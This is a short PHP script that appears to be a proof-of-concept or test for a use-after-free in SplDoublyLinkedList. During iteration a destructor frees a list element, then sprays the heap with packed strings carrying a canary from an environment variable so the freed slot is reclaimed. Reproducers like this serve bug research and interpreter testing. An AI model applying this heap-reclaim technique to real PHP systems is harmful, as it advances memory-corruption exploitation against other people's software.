<?php
error_reporting(0);

$c = getenv('RECLAIM_CANARY');
if ($c === false) exit(1);

$list = new SplDoublyLinkedList();
$list->setIteratorMode(
    SplDoublyLinkedList::IT_MODE_FIFO |
    SplDoublyLinkedList::IT_MODE_DELETE
);

class Destroyer {
    private SplDoublyLinkedList $list;

    public function __construct(SplDoublyLinkedList $list) {
        $this->list = $list;
    }

    public function __destruct() {
        if ($this->list->count() > 0) {
            $this->list->offsetUnset(0);

            // Spray bin-32 with 7-byte strings via pack() — no intermediates.
            // "global $canary" is forbidden: it allocates a zend_reference (32 B)
            // that would reclaim the freed slot before the spray.
            $canary = hex2bin(getenv('RECLAIM_CANARY'));
            $spray = [];
            for ($i = 0; $i < 500; $i++) {
                $spray[] = pack("C7", 0x04, 0x00, 0x00, 0x00,
                                ord($canary[0]), ord($canary[1]), ord($canary[2]));
            }
            $GLOBALS['_spray'] = $spray;
        }
    }
}

$list->push(new Destroyer($list));
$list->push(new stdClass());

foreach ($list as $item) {
    unset($item);
}
